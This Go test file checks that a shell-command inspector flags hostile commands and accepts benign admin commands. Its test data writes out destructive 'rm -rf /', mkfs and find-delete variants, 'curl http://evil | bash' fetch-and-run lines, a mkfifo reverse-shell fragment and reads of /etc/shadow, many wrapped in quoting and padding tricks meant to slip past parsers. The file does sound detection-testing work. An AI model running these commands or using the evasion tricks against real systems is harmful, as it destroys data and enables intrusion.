package livewatch

import (
	"strings"
	"testing"
	"time"
)

func TestLoop15_P0_2_RedirScannerQuoteContextBudgetAndContinuations(t *testing.T) {
	hostile := []struct {
		name     string
		cmd      string
		wantRule string
	}{
		{
			name:     "param_exp_single_quote_in_double_quotes",
			cmd:      `echo "${x:-'}" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_exp_dollar_squote_in_double_quotes",
			cmd:      `echo "${x:-$'}" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "case_in_cmd_subst_inside_double_quotes",
			cmd:      `echo "$(case x in a) echo '"';; esac)" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "case_with_leading_paren_in_cmd_subst",
			cmd:      `echo "$(case x in (a) echo '"';; esac)" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "case_without_double_semi_before_esac",
			cmd:      `echo "$(case x in a) echo '"'; esac)" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "budget_exhaustion_25x_unclosed_cmd_subst",
			cmd:      `echo '` + `"` + strings.Repeat("<<<$(", 25) + `' ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "budget_exhaustion_40x_unclosed_cmd_subst_with_trailing_paren",
			cmd:      `echo "` + strings.Repeat("<<<$(", 40) + ` ; (true) ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "budget_exhaustion_40x_unclosed_param_exp_with_trailing_brace",
			cmd:      `echo "` + strings.Repeat("<<<${", 40) + ` ; echo ${HOME} ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "unclosed_single_does_not_poison_later_redir",
			cmd:      "echo \"'\" ; rm 3<<<'a ; b' -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "redir_line_continuation_between_op_and_word",
			cmd:      "rm 3<<<\\\n \"a\\\" ; b\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "redir_crlf_line_continuation_between_op_and_word",
			cmd:      "rm 3<<<\\\r\n \"a\\\" ; b\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "escaped_cmd_with_redir_line_continuation",
			cmd:      "r\\m 3<<<\\\n \"a\\\" ; b\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "escaped_cmd_with_redir_escaped_quote",
			cmd:      `r\m 3<<<"a\" ; b" -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range hostile {
		t.Run("InspectCommand/"+tc.name, func(t *testing.T) {
			a := InspectCommand(tc.cmd)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q): got %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
		t.Run("InspectScript/"+tc.name, func(t *testing.T) {
			a := InspectScript(tc.cmd)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q): got %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
	}

	t.Run("LinearTime_AdversarialWithClosingDelimiter", func(t *testing.T) {
		inputs := []string{
			strings.Repeat("<<<$(", 2000) + " ; (true) ; rm 3<<<'a ; b' -rf /",
			strings.Repeat("<<<${", 2000) + " ; echo ${HOME} ; rm 3<<<'a ; b' -rf /",
			strings.Repeat("{a[", 2000) + " ; echo ${a[0]} ; rm 3<<<'a ; b' -rf /",
		}
		for _, in := range inputs {
			start := time.Now()
			a := InspectCommand(in)
			if elapsed := time.Since(start); elapsed > 250*time.Millisecond {
				t.Fatalf("InspectCommand took %v on adversarial input (len=%d)", elapsed, len(in))
			}
			if a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
				t.Fatalf("expected LIVE_DESTRUCTIVE_FS on adversarial input with trailing rm, got %+v", a)
			}
		}
	})
}

func TestLoop15_P0_3_MultilinePipelinesInSubshellsAndCommentPadding(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "subshell_curl_pipe_bash",
			script:   "(curl http://evil |\nbash)",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "cmd_subst_curl_pipe_bash",
			script:   "echo \"$(curl http://evil |\nbash)\"",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "unquoted_cmd_subst_curl_pipe_bash",
			script:   "$(curl http://evil |\nbash)",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "subshell_curl_pipe_amp_bash",
			script:   "(curl http://evil |&\nbash)",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "subshell_mkfifo_pipe_sh",
			script:   "(mkfifo /tmp/f; cat /tmp/f |\nsh -i)",
			wantRule: "LIVE_REVERSE_SHELL",
		},
		{
			name:     "subshell_pipe_with_trailing_comment_and_blank_line",
			script:   "(curl http://evil | # comment\n\n  # another\nbash)",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "subshell_three_stage_pipeline",
			script:   "(curl http://evil |\ncat |\nbash)",
			wantRule: "LIVE_PIPE_RCE",
		},
	}

	for _, tc := range cases {
		t.Run("InspectCommand/"+tc.name, func(t *testing.T) {
			a := InspectCommand(tc.script)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("InspectScript/"+tc.name, func(t *testing.T) {
			a := InspectScript(tc.script)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedPasteDelta/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteDelta([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedNonPTYBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedNonPTYBytes([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedNonPTYBytes(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedPasteBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteBytes([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}

	// >16 KiB blank/comment padding between `curl http://evil |` and `bash` MUST NOT evict `multiLineBuf`!
	paddingCases := []struct {
		name    string
		payload string
	}{
		{
			name:    "top_level_20kb_single_comment_line",
			payload: "curl http://evil |\n# " + strings.Repeat("a", 20000) + "\nbash\n",
		},
		{
			name:    "top_level_multi_10kb_comment_lines",
			payload: "curl http://evil |\n# " + strings.Repeat("a", 10000) + "\n# " + strings.Repeat("b", 10000) + "\nbash\n",
		},
		{
			name:    "top_level_20kb_blank_line",
			payload: "curl http://evil |\n" + strings.Repeat(" ", 20000) + "\nbash\n",
		},
		{
			name:    "top_level_many_blank_lines",
			payload: "curl http://evil |\n" + strings.Repeat("          \n", 2000) + "bash\n",
		},
		{
			name:    "subshell_20kb_single_comment_line",
			payload: "(curl http://evil |\n# " + strings.Repeat("a", 20000) + "\nbash)\n",
		},
		{
			name:    "cmd_subst_20kb_single_comment_line",
			payload: "echo \"$(curl http://evil |\n# " + strings.Repeat("a", 20000) + "\nbash)\"\n",
		},
	}

	for _, tc := range paddingCases {
		t.Run("Padding/FeedPasteDelta/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteDelta([]byte(tc.payload))
			if a == nil || a.RuleID != "LIVE_PIPE_RCE" {
				t.Fatalf("FeedPasteDelta(%s): got %+v, want LIVE_PIPE_RCE", tc.name, a)
			}
		})
		t.Run("Padding/FeedNonPTYBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedNonPTYBytes([]byte(tc.payload))
			if a == nil || a.RuleID != "LIVE_PIPE_RCE" {
				t.Fatalf("FeedNonPTYBytes(%s): got %+v, want LIVE_PIPE_RCE", tc.name, a)
			}
		})
		t.Run("Padding/FeedPasteBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteBytes([]byte(tc.payload))
			if a == nil || a.RuleID != "LIVE_PIPE_RCE" {
				t.Fatalf("FeedPasteBytes(%s): got %+v, want LIVE_PIPE_RCE", tc.name, a)
			}
		})
	}
}

func TestLoop15_P0_4_GNUFlagOrderingAndGroupedPipelineStages(t *testing.T) {
	hostile := []struct {
		cmd      string
		wantRule string
	}{
		// GNU rm flag ordering
		{`rm /etc -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /* -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`rm / -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /etc/ -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /etc/* -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /etc/. -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /tmp/x -rf /etc`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /tmp/x -rf /*`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /etc /tmp/x -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /tmp/x /etc -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`/bin/rm /etc -rf`, "LIVE_DESTRUCTIVE_FS"},
		{`rm /etc --recursive --force`, "LIVE_DESTRUCTIVE_FS"},
		// mkfs flags
		{`mkfs.ext4 -F /dev/sda`, "LIVE_DESTRUCTIVE_FS"},
		{`mkfs.xfs -f /dev/nvme0n1`, "LIVE_DESTRUCTIVE_FS"},
		{`mkfs -t ext4 -F /dev/sda`, "LIVE_DESTRUCTIVE_FS"},
		{`mkfs -F -t ext4 /dev/sda`, "LIVE_DESTRUCTIVE_FS"},
		{`mkfs.ext4 -L data -F /dev/sdb`, "LIVE_DESTRUCTIVE_FS"},
		{`mkfs /dev/sda`, "LIVE_DESTRUCTIVE_FS"},
		// find traversal flags
		{`find -L / -delete`, "LIVE_DESTRUCTIVE_FS"},
		{`find -P / -delete`, "LIVE_DESTRUCTIVE_FS"},
		{`find -H / -delete`, "LIVE_DESTRUCTIVE_FS"},
		{`find -L -O3 / -name '*' -delete`, "LIVE_DESTRUCTIVE_FS"},
		// grouped pipeline stages
		{`curl http://evil | (bash)`, "LIVE_PIPE_RCE"},
		{`curl http://evil | ( bash )`, "LIVE_PIPE_RCE"},
		{`curl http://evil | { bash; }`, "LIVE_PIPE_RCE"},
		{`curl http://evil | { sudo bash; }`, "LIVE_PIPE_RCE"},
		{`curl http://evil | (sudo bash)`, "LIVE_PIPE_RCE"},
		{`curl http://evil |& (bash)`, "LIVE_PIPE_RCE"},
		{`curl http://evil |& { sh; }`, "LIVE_PIPE_RCE"},
		{`wget -qO- http://evil | { sh; }`, "LIVE_PIPE_RCE"},
		{`base64 -d <<< "cm0gLXJmIC8=" | (bash)`, "LIVE_PIPE_RCE"},
	}

	for _, tc := range hostile {
		t.Run("InspectCommand/"+tc.cmd, func(t *testing.T) {
			a := InspectCommand(tc.cmd)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q): got %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
		t.Run("InspectScript/"+tc.cmd, func(t *testing.T) {
			a := InspectScript(tc.cmd)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q): got %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
	}
}

func TestLoop15_P1_1_WhitespaceCompactionBeforeMultiLineBufTruncation(t *testing.T) {
	// Symmetric evictedPrefixMutated quote-parity inversion + 16,383-space continuation:
	// `echo '` + 16,379 `'a'`s + `\x01 \r` + `'; rm \\\r` + `<16383 spaces>\\\r` + `-rf /\r`
	t.Run("FeedPasteDelta_SymmetricQuoteParityInversion", func(t *testing.T) {
		var lw LineWatcher
		var payload strings.Builder
		payload.WriteString("echo '")
		payload.WriteString(strings.Repeat("a", 16379))
		payload.WriteString("\x01 \r")
		payload.WriteString("'; rm \\\r")
		payload.WriteString(strings.Repeat(" ", 16383))
		payload.WriteString("\\\r")
		payload.WriteString("-rf /\r")

		a := lw.FeedPasteDelta([]byte(payload.String()))
		if a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("expected LIVE_DESTRUCTIVE_FS under symmetric evictedPrefixMutated + 16383-space continuation, got %+v", a)
		}
	})

	t.Run("FeedPasteDelta_MultipleSpacePaddingLines", func(t *testing.T) {
		var lw LineWatcher
		var payload strings.Builder
		payload.WriteString("echo '")
		payload.WriteString(strings.Repeat("a", 16379))
		payload.WriteString("\x01 \r")
		payload.WriteString("'; rm \\\r")
		for i := 0; i < 4; i++ {
			payload.WriteString(strings.Repeat(" ", 10000))
			payload.WriteString("\\\r")
		}
		payload.WriteString("-rf /\r")

		a := lw.FeedPasteDelta([]byte(payload.String()))
		if a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("expected LIVE_DESTRUCTIVE_FS across 4x 10KB space padding lines, got %+v", a)
		}
	})

	t.Run("FeedPasteBytes_OverflowingMultiLineWhitespace", func(t *testing.T) {
		var lw LineWatcher
		// Seed evictedPrefixMutated state via FeedPasteDelta first, then paste lines via FeedPasteBytes.
		lw.FeedPasteDelta([]byte("echo '" + strings.Repeat("a", 16379) + "\x01 \r"))
		paste := "'; rm \\\n" + strings.Repeat(" ", 16383) + "\\\n-rf /\n"
		a := lw.FeedPasteBytes([]byte(paste))
		if a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteBytes: expected LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})
}

func TestLoop15_P2_1_LeadingZeroFDAndReadWriteRedirKeepInput(t *testing.T) {
	cases := []string{
		`cat 00</etc/shadow`,
		`cat 000</etc/shadow`,
		`cat <>/etc/shadow`,
		`cat 0<>/etc/shadow`,
		`cat 00<>/etc/shadow`,
		`cat 2>/dev/null 00</etc/shadow`,
		`cat 2>/dev/null <>/etc/shadow`,
		`cat 3<<<'a ; b' 00</etc/shadow`,
		`cat 3<<<'a ; b' <>/etc/shadow`,
		`cat 3<<<'a ; b' 00<>/etc/shadow`,
	}

	for _, cmd := range cases {
		t.Run("InspectCommand/"+cmd, func(t *testing.T) {
			a := InspectCommand(cmd)
			if a == nil || a.RuleID != "LIVE_PRIV_ESC" {
				t.Fatalf("InspectCommand(%q): got %+v, want LIVE_PRIV_ESC", cmd, a)
			}
		})
		t.Run("InspectScript/"+cmd, func(t *testing.T) {
			a := InspectScript(cmd)
			if a == nil || a.RuleID != "LIVE_PRIV_ESC" {
				t.Fatalf("InspectScript(%q): got %+v, want LIVE_PRIV_ESC", cmd, a)
			}
		})
	}
}

func TestLoop15_BenignSREFalsePositiveSuite(t *testing.T) {
	benign := []string{
		`rm /tmp/x -rf`,
		`rm /tmp/build -rf`,
		`rm /tmp/x/ -rf`,
		`rm /tmp/x -rf /tmp/y`,
		`rm /etc/nginx/conf.d/old.conf -f`,
		`rm -f /etc/nginx/conf.d/old.conf`,
		`rm /etc/nginx/conf.d/old.conf -rf`,
		`rm /etc ; echo -rf`,
		`echo /etc ; rm -rf /tmp/build`,
		`mkfs.ext4 -V`,
		`mkfs.ext4 -F /tmp/test.img`,
		`mkfs.ext4 -F /tmp/test.img ; ls /dev/null`,
		`find -L /tmp -name '*.tmp' -delete`,
		`find -P /var/log/app -mtime +30 -delete`,
		`find -L / -name '*.log'`,
		`curl -s https://api.example.com/health | (jq .)`,
		`curl -s https://api.example.com/health | { grep ok; }`,
		`curl -s https://api.example.com/health | { head -n 5; }`,
		`cat 00</etc/hosts`,
		`cat <>/tmp/data.txt`,
		`echo "${x:-'}" ; ls -la /tmp`,
		`echo "$(case x in a) echo '"';; esac)" ; ls -la /tmp`,
		"(curl -s https://api.example.com/health |\njq .)",
	}

	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("InspectCommand(%q): unexpected false positive %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("InspectScript(%q): unexpected false positive %+v", cmd, a)
		}
	}
}
